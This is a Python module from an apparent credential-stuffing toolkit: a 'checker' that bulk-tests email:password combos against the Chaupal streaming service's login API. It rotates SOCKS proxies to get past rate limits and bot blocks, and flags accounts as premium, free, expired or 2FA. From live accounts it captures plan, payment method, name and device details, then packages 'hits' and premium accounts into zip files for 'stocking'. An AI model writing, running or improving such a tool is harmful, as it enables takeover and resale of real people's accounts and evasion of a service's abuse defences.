"""Chaupal checker (requests-only, no browser).

Route from Mohamad's OpenBullet config text only 2026-12-16
(never run, own implementation; its device-delink step is NOT
implemented — destructive):
  GET  chaupalapi.revlet.net/service/api/v1/get/token
       ?tenant_code=chaupal&box_id=<uuid>&product=chaupal...
       -> {status:true, response:{sessionId, countryCode}}
  POST chaupalapi.revlet.net/service/api/auth/v1/signin
       headers Box-Id/Session-Id/Tenant-Code: chaupal
       {login_id, login_key, manufacturer:"123", login_mode:1}
       -> status:true + auth_token + packages[{name,expiryDate}]
          + isEmailVerified; dummy live 2026-12-16: HTTP 200
          status:false "Email is not registered." (real verdict,
          no captcha); config keycheck: "Invalid password".
  GET  service/api/auth/user/activepackages (same session)
       -> currencySymbol, packageType, content_restricted,
          saleAmount, concurrent_streams, gatewayName.
Premium ONLY explicit package with future expiryDate; packages
== [] explicit = Free; package past expiry = Expired; package
without expiry / no packages evidence = plan-unknown, never
stocked. Problem/2FA excluded. Tokens never stored/printed.
Premium capture NOT live-proven yet (dummy only, no combo
accounts were checked).
"""
from __future__ import annotations
import os, re, threading, time, uuid
import streamcheck as sc

SERVICE = "Chaupal"; EMOJI = "📺"; CMD = "chaupal"; TV_CMD = "chaupal"
BULK_CAP = 500; BULK_CONCURRENCY = 8; BULK_DELAY_S = 0; GATE_START = 4
STOP_VERDICTS = sc.STOP_VERDICTS
MAX_ACCOUNTS_PER_CODE = sc.MAX_ACCOUNTS_PER_CODE
BASE = os.environ.get("CHAUPAL_BASE", "https://chaupalapi.revlet.net")
SESSION_COOKIE_NAMES = ()
parse_chaupal_accounts_detailed = sc.parse_accounts_detailed
decode_qr_image = sc.decode_qr_image
_account_strength = sc.account_strength
_UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
       "AppleWebKit/537.36 (KHTML, like Gecko) "
       "Chrome/144.0.0.0 Safari/537.36")

def parse_chaupal_cookies(data, filename=""): return []
def extract_chaupal_code(text): return None

def _proxies():
    env = os.environ.get("CHAUPAL_PROXIES", "").strip()
    if env: return [p.strip() for p in env.split(",") if p.strip()]
    return [None] + ["socks5h://127.0.0.1:%d" % p
                     for p in (18081, 18082, 18084, 18085)]
_ROT = {"idx": 0, "bad_until": {}}; _LOCK = threading.Lock()
def _next_proxy(bad=None):
    pool = _proxies(); now = time.time()
    with _LOCK:
        if bad: _ROT["bad_until"][bad] = now + 120
        for step in range(len(pool)):
            cand = pool[(_ROT["idx"] + step) % len(pool)]
            if _ROT["bad_until"].get(cand, 0) <= now:
                _ROT["idx"] = (_ROT["idx"] + step + 1) % len(pool)
                return cand
        cand = pool[_ROT["idx"] % len(pool)]; _ROT["idx"] += 1
        return cand

def _session(proxy=None):
    return sc.make_session("https://www.chaupal.com",
                           "https://www.chaupal.com/", proxy=proxy)
def _fail(verdict, detail, email=None):
    return {"alive": False, "verdict": verdict, "detail": detail,
            "email": email,
            "capture": {"email_masked": sc.mask_email(email),
                        "checked_at": sc.checked_at()},
            "token": None}

_SENSITIVE = {"auth_token", "accesstoken", "refreshtoken",
              "access_token", "refresh_token", "token", "password",
              "login_key", "email", "mail", "phone", "address",
              "ip", "session", "sessionid", "cookie", "boxid",
              "box_id", "date_of_birth", "dob"}
def _flatten(obj, prefix="", out=None, depth=0):
    out = {} if out is None else out
    if depth > 6: return out
    if isinstance(obj, dict):
        for k, v in obj.items():
            if str(k).lower() in _SENSITIVE: continue
            path = "%s.%s" % (prefix, k) if prefix else str(k)
            if isinstance(v, dict):
                if v: _flatten(v, path, out, depth + 1)
            elif isinstance(v, list):
                if v and all(not isinstance(x, (dict, list))
                             for x in v):
                    out[path] = ", ".join(str(x)[:40] for x in v[:6])
                elif v:
                    out[path + " (count)"] = len(v)
                    for x in v[:3]: _flatten(x, path, out, depth + 1)
            elif v not in (None, ""):
                text = v if isinstance(v, (bool, int, float)) \
                    else str(v)[:90]
                if isinstance(text, str) and "@" in text: continue
                out[path] = text
    elif isinstance(obj, list):
        for x in obj[:3]: _flatten(x, prefix, out, depth + 1)
    return out
def _extra(*bodies):
    extra = {}
    for b in bodies:
        if isinstance(b, (dict, list)):
            for p, v in _flatten(b).items():
                extra.setdefault(p, v)
    return dict(list(extra.items())[:80])

def _unwrap(body):
    if isinstance(body, dict):
        for key in ("response", "data", "result"):
            inner = body.get(key)
            if isinstance(inner, (dict, list)):
                return inner
    return body

def _packages(*bodies):
    """(packages list or None, explicit_empty bool)."""
    found = None
    for body in bodies:
        for cand in (body, _unwrap(body)):
            if isinstance(cand, dict) and "packages" in cand:
                pkgs = cand.get("packages")
                if isinstance(pkgs, list):
                    if pkgs: return pkgs, False
                    found = []
            elif isinstance(cand, list) and cand and \
                    all(isinstance(x, dict) for x in cand) and \
                    any("expiryDate" in x or "packageType" in x
                        or "saleAmount" in x for x in cand):
                return cand, False
    return found, found == []

_CURRENCY = {"$": "USD", "€": "EUR", "£": "GBP", "₹": "INR",
             "A$": "AUD", "CA$": "CAD", "HK$": "HKD", "S$": "SGD"}

def build_capture(email, signin_body=None, active_body=None,
                  devices_count=None, live_check=""):
    bodies = [b for b in (signin_body, active_body) if b]
    pkgs, explicit_empty = _packages(signin_body, active_body)
    pkg = {}
    expiry = None
    if pkgs:
        def _exp(p):
            raw = sc.deep(p, ("expiryDate", "expiry", "expireDate",
                              "endDate", "validTill", "valid_until"))
            text = sc.fmt_date(raw)
            return text if text and re.match(r"\d{4}-\d{2}-\d{2}",
                                             str(text)) else None
        ranked = sorted((p for p in pkgs if isinstance(p, dict)),
                        key=lambda p: _exp(p) or "")
        if ranked:
            pkg = ranked[-1]; expiry = _exp(pkg)
    days = sc.days_left(expiry)
    blob = " ".join(str(_flatten(b)).lower() for b in bodies)
    problem = bool(any(w in blob for w in (
        "banned", "suspended", "disabled", "account locked",
        "terminated", "deactivated"))) or None
    on_hold = bool(any(w in blob for w in (
        "on_hold", "on hold", "grace", "past_due", "paused",
        "payment_failed", "payment failed"))) or None
    plan = sc.scalar(sc.deep(pkg, ("name", "packageName",
                                   "planName", "title"))) or \
        sc.scalar(sc.deep(active_body or {}, ("name", "packageName",
                                              "planName")))
    if pkgs and expiry and days is not None and days >= 0 \
            and not problem and not on_hold:
        is_premium, plan_active, plan_unknown, status = \
            True, True, False, "Active"
        plan = plan or "Chaupal Premium"
    elif pkgs and expiry and days is not None and days < 0:
        is_premium, plan_active, plan_unknown, status = \
            False, False, False, "Expired"
    elif explicit_empty:
        is_premium, plan_active, plan_unknown, status = \
            False, False, False, "Free"
        plan = "Free"; expiry = days = None
    else:
        # Package without expiry, or no packages evidence at
        # all: login alone never proves premium.
        is_premium, plan_active, plan_unknown, status = \
            None, None, True, "Plan unknown"
    if on_hold and pkgs and expiry and days is not None \
            and days >= 0 and not problem:
        is_premium, plan_active, plan_unknown, status = \
            False, False, False, "On Hold"
    price = sc.deep(pkg, ("saleAmount", "price", "amount")) or \
        sc.deep(active_body or {}, ("saleAmount", "price", "amount"))
    currency = sc.scalar(sc.deep(pkg, ("currency", "currencyCode"))) \
        or sc.scalar(sc.deep(active_body or {},
                             ("currency", "currencyCode")))
    if not currency:
        symbol = sc.scalar(sc.deep(pkg, ("currencySymbol",))) or \
            sc.scalar(sc.deep(active_body or {},
                              ("currencySymbol",)))
        currency = _CURRENCY.get(symbol, symbol)
    streams_raw = sc.deep(pkg, ("concurrent_streams",
                                "concurrentStreams", "streams")) or \
        sc.deep(active_body or {}, ("concurrent_streams",
                                    "concurrentStreams"))
    streams = None
    if streams_raw is not None:
        m = re.search(r"(\d+)", str(streams_raw))
        streams = int(m.group(1)) if m else sc.scalar(streams_raw)
    # Country only from account/package fields — the token
    # endpoint countryCode is egress geo, never the account's.
    country = None
    for body in (pkg, _unwrap(signin_body), active_body):
        if isinstance(body, dict):
            country = sc.scalar(sc.deep(body, (
                "countryCode", "country", "registrationCountry",
                "billingCountry", "country_code")))
            if country: break
    if isinstance(country, str):
        country = country.strip().upper()
        if not re.fullmatch(r"[A-Z]{2}", country): country = None
    user = _unwrap(signin_body)
    user = user if isinstance(user, dict) else {}
    member_since = sc.fmt_date(sc.deep(user, (
        "createdAt", "registrationDate", "joinDate", "signupDate",
        "memberSince")))
    if member_since and not re.match(r"\d{4}-\d{2}-\d{2}",
                                     str(member_since)):
        member_since = None
    auto_renew = sc.deep(pkg, ("autoRenew", "auto_renew",
                               "isAutoRenew", "renew")) or \
        sc.deep(active_body or {}, ("autoRenew", "auto_renew"))
    cap = {
        "membership": ("Premium" if is_premium is True
                       and plan_active else
                       "On-Hold" if status == "On Hold" else
                       "Expired" if status == "Expired" else
                       "Free" if status == "Free" else
                       "Plan unknown"),
        "plan": plan,
        "plan_type": sc.scalar(sc.deep(pkg, ("packageType",
                                             "planType", "type"))) or
                     sc.scalar(sc.deep(active_body or {},
                                       ("packageType",))),
        "plan_detail": sc.scalar(sc.deep(
            pkg, ("content_restricted", "contentRestricted"))) or
            sc.scalar(sc.deep(active_body or {},
                              ("content_restricted",))),
        "subscription_status": status, "is_premium": is_premium,
        "plan_active": plan_active,
        "plan_unknown": True if plan_unknown else None,
        "expiry": expiry,
        "next_payment_date": expiry if is_premium else None,
        "days_left": days,
        "auto_renew": auto_renew if isinstance(auto_renew, bool)
                      else sc.scalar(auto_renew),
        "on_hold": on_hold, "price": sc.scalar(price),
        "currency": currency, "streams": streams,
        "payment_method": sc.scalar(sc.deep(
            pkg, ("gatewayName", "paymentMethod", "gateway"))) or
            sc.scalar(sc.deep(active_body or {},
                              ("gatewayName", "paymentMethod"))),
        "username": sc.scalar(sc.deep(user, (
            "username", "userName", "name", "fullName",
            "displayName"))),
        "name": sc.scalar(sc.deep(user, ("fullName", "name",
                                         "displayName"))),
        "email_masked": sc.mask_email(email),
        "email_verified": sc.deep(user, ("isEmailVerified",
                                         "emailVerified",
                                         "verified")),
        "country": country,
        "language": sc.scalar(sc.deep(user, ("language", "locale",
                                             "displayLangCode"))),
        "devices_count": devices_count,
        "member_since": member_since,
        "account_id": sc.scalar(sc.deep(user, (
            "userId", "id", "accountId", "customerId"))),
        "problem": problem,
        "extra_fields": _extra(signin_body, active_body),
        "login_route": None, "live_check": live_check or None,
        "checked_at": sc.checked_at(),
    }
    return cap

def _headers(box, session_id=None):
    h = {"User-Agent": _UA, "Origin": "https://www.chaupal.com",
         "Referer": "https://www.chaupal.com/",
         "Accept": "application/json, text/plain, */*"}
    if session_id:
        h.update({"Box-Id": box, "Session-Id": session_id,
                  "Tenant-Code": "chaupal"})
    return h

def _login_once(email, password, s):
    box = str(uuid.uuid4())
    try:
        resp = s.get(BASE + "/service/api/v1/get/token", params={
            "tenant_code": "chaupal", "box_id": box,
            "product": "chaupal", "device_id": "5",
            "display_lang_code": "ENG",
            "device_sub_type": "Chrome,144.0.0.0,Windows",
            "timezone": "America/Los_Angeles"},
            headers=_headers(box), timeout=15)
    except Exception as exc:
        return ("rotate",
                "network_timeout" if sc._is_timeout(exc)
                else "network",
                "Chaupal token %s — password NOT proven wrong."
                % type(exc).__name__)
    data = sc.resp_json(resp)
    session_id = sc.deep(data, ("sessionId",))
    if resp.status_code == 429:
        return ("rotate", "rate_limited",
                "Chaupal rate-limited — password NOT proven wrong.")
    if resp.status_code == 403:
        return ("rotate", "bot_blocked",
                "Chaupal blocked (403) — password NOT tested; "
                "rotating egress.")
    if resp.status_code != 200 or not session_id:
        return ("rotate", "network",
                "Chaupal session token failed (HTTP %s) — "
                "password NOT proven wrong." % resp.status_code)
    headers = _headers(box, session_id)
    try:
        resp = s.post(BASE + "/service/api/auth/v1/signin", json={
            "login_id": email, "login_key": password,
            "manufacturer": "123", "login_mode": 1},
            headers=headers, timeout=15, allow_redirects=False)
    except Exception as exc:
        return ("rotate",
                "network_timeout" if sc._is_timeout(exc)
                else "network",
                "Chaupal login %s — password NOT proven wrong."
                % type(exc).__name__)
    text = resp.text or ""; data = sc.resp_json(resp)
    low = text.lower()
    if "invalid password" in low or "not registered" in low or \
            "no identifier exists" in low or \
            "incorrect password" in low:
        return _fail("wrong_password",
                     "Chaupal email/password doesn't match.", email)
    if resp.status_code == 429 or "too many" in low:
        return ("rotate", "rate_limited",
                "Chaupal rate-limited — password NOT proven wrong.")
    if any(k in low for k in ("captcha", "cf-chl",
                              "verify you are human")):
        return ("rotate", "captcha",
                "Chaupal captcha — password NOT tested.")
    if resp.status_code == 403:
        return ("rotate", "bot_blocked",
                "Chaupal blocked (403) — password NOT tested; "
                "rotating egress.")
    ok = data.get("status") is True or \
        bool(sc.deep(data, ("auth_token",)))
    if resp.status_code in (200, 201) and ok:
        active = None; devices_count = None
        try:
            r = s.get(BASE + "/service/api/auth/user/"
                      "activepackages", headers=headers, timeout=12)
            if r.status_code == 200:
                active = sc.resp_json(r)
        except Exception:
            pass
        token = sc.deep(data, ("auth_token",))
        if token:
            try:
                r = s.get(BASE + "/service/api/auth/linked/"
                          "devices/list",
                          params={"auth_token": token},
                          headers=headers, timeout=12)
                if r.status_code == 200:
                    dev = _unwrap(sc.resp_json(r))
                    if isinstance(dev, list):
                        devices_count = len(dev)
                    elif isinstance(dev, dict):
                        lst = sc.deep(dev, ("devices", "list"))
                        if isinstance(lst, list):
                            devices_count = len(lst)
            except Exception:
                pass
        cap = build_capture(email, data, active, devices_count,
                            live_check="login ok")
        cap["login_route"] = "chaupal mail:pass (revlet signin)"
        return {"alive": True, "verdict": "alive",
                "detail": "Chaupal login ok.", "email": email,
                "capture": cap, "token": None}
    if any(k in low for k in ("otp", "verification code",
                              "two_factor", "2fa")):
        cap = build_capture(email, live_check="login needs 2FA")
        cap["twofa"] = True
        return {"alive": True, "verdict": "twofa",
                "detail": "Chaupal verification required — "
                          "never stocked.",
                "email": email, "capture": cap, "token": None}
    if resp.status_code >= 500:
        return ("rotate", "network",
                "Chaupal server HTTP %s — password NOT proven "
                "wrong." % resp.status_code)
    return _fail("login_rejected",
                 "Chaupal login rejected (HTTP %s) — password "
                 "NOT proven wrong." % resp.status_code, email)

def check_chaupal_account(email, password, session=None):
    if session is not None:
        r = _login_once(email, password, session)
        return _fail(r[1], r[2], email) \
            if isinstance(r, tuple) else r
    proxy = _next_proxy(); last = None
    for attempt in range(2):
        r = _login_once(email, password, _session(proxy=proxy))
        if not (isinstance(r, tuple) and r
                and r[0] == "rotate"):
            return r
        last = r; proxy = _next_proxy(bad=proxy)
    return _fail(last[1], last[2], email)

def check_chaupal_cookies(cookies, source_name=""):
    return _fail("session_expired",
                 "Chaupal cookie checking is not proven — "
                 "send mail:pass instead.")
def try_chaupal_tv_login(code, accounts, session_factory=None):
    return {"ok": False, "verdict": "tv_not_proven",
            "detail": "Chaupal TV code login not proven here.",
            "tried": 0, "account": None}

CAPTURE_ROWS = [
    ("Membership", "membership"), ("Plan", "plan"),
    ("Plan type", "plan_type"), ("Plan detail", "plan_detail"),
    ("Status", "subscription_status"), ("Premium", "is_premium"),
    ("Plan active", "plan_active"), ("Expiry", "expiry"),
    ("Next payment date", "next_payment_date"),
    ("Days left", "days_left"), ("Auto-renew", "auto_renew"),
    ("On Hold", "on_hold"), ("Price", "price"),
    ("Currency", "currency"), ("Streams", "streams"),
    ("Payment", "payment_method"), ("Username", "username"),
    ("Name", "name"), ("Email", "email_masked"),
    ("Email verified", "email_verified"), ("Country", "country"),
    ("Language", "language"), ("Devices", "devices_count"),
    ("Member since", "member_since"),
    ("Extra fields", "extra_fields"), ("Account ID", "account_id"),
    ("Login route", "login_route"), ("Live check", "live_check"),
    ("Checked at", "checked_at"),
]
_FREE_NA = {"expiry", "next_payment_date", "days_left",
            "auto_renew", "on_hold", "price", "currency",
            "streams", "payment_method"}
_GROUPS = [
    ("Plan", "crown", "👑",
     ("membership", "plan", "plan_type", "plan_detail",
      "subscription_status", "is_premium", "plan_active",
      "expiry", "next_payment_date", "days_left", "auto_renew",
      "on_hold", "price", "currency", "streams")),
    ("Payment", "card", "💳", ("payment_method",)),
    ("Account", "user", "👤",
     ("username", "name", "email_masked", "email_verified",
      "country", "language", "devices_count", "member_since",
      "extra_fields", "account_id")),
    ("Check", "key", "🔑",
     ("login_route", "live_check", "checked_at")),
]
def plain_capture(cap, mailpass=None):
    return sc.plain_capture(cap, CAPTURE_ROWS, _FREE_NA, mailpass)
def format_chaupal_card(cap, footer=None):
    return sc.format_card(SERVICE, EMOJI, cap, CAPTURE_ROWS,
                          _GROUPS, _FREE_NA, footer)
def format_chaupal_failure(verdict, detail):
    return sc.format_failure(SERVICE, EMOJI, verdict, detail, CMD)
def format_chaupal_progress(done, total, hits=0, premium=0, free=0,
                            failed=0, stage="checking", skipped=0,
                            elapsed_s=None, last_hits=None,
                            bad=None, errors=None, on_hold=0,
                            expired=0):
    return sc.format_progress(
        SERVICE, EMOJI, done, total, hits, premium, free, failed,
        stage, skipped, elapsed_s=elapsed_s, last_hits=last_hits,
        bad=bad, errors=errors, on_hold=on_hold, expired=expired)
def format_chaupal_summary(results, total, meta=None, stopped=None):
    return sc.format_summary(SERVICE, EMOJI, CMD, results, total,
                             meta, stopped)
def render_results_file(results, source_name="", meta=None,
                        stopped=None, total=None):
    return sc.render_results(SERVICE, CAPTURE_ROWS, _FREE_NA,
                             results, source_name, meta, stopped,
                             total)
def build_hits_zip(results, source_name=""):
    return sc.build_zip(SERVICE, CAPTURE_ROWS, _FREE_NA, results,
                        source_name)
def build_premium_zip(results, source_name=""):
    return sc.build_premium_zip(SERVICE, CAPTURE_ROWS, _FREE_NA,
                                results, source_name)
